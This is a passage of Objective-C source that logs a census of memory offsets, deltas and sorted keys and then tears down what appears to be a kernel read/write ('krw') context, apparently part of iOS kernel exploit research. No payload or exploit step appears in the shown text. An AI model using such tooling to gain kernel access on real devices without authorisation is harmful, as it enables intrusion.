              for (int k = 0; k < nd && k < 8; k++) TXMP1_LOG(@"DELTA m=%d delta=%#llx cnt=%llu", m, (unsigned long long)deltas[k], (unsigned long long)dcnt[k]);
              // Top asOff offsets
              for (int pass = 0; pass < 6; pass++) {
                  uint32_t best = 0; int bi = -1;
                  for (int i = 0; i < 2048; i++) if (asOffCnt[i] > best) { best = asOffCnt[i]; bi = i; }
                  if (bi < 0) break;
                  TXMP1_LOG(@"ASOFF m=%d off=%#x cnt=%u", m, bi * 8, best);
                  asOffCnt[bi] = 0;
              }
              P1xSortKeys(keys, nk);
              for (int k = 0; k < nk && k < 15; k++) {
                  TXMP1_LOG(@"CATKEY m=%d k=%d o=%#x pOff=%#x csOff=%#x delta=%#llx cnt=%u sel=%u na=%u nout=%u c0=%#llx c1=%#llx",
                            m, k, keys[k].o, keys[k].pOff, keys[k].csOff, (unsigned long long)((int64_t)keys[k].csOff - (int64_t)keys[k].o),
                            keys[k].cnt, keys[k].sel, keys[k].na, keys[k].nout, (unsigned long long)keys[k].c0, (unsigned long long)keys[k].c1);
              }
          }
          free(asOffCnt);
          free(buf);
      }

      gEStop = 1; __sync_synchronize();
      pthread_join(wth, NULL);
      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d CENSUS END", ds);
      finish(ds == KRWStatusOK);
    });
}
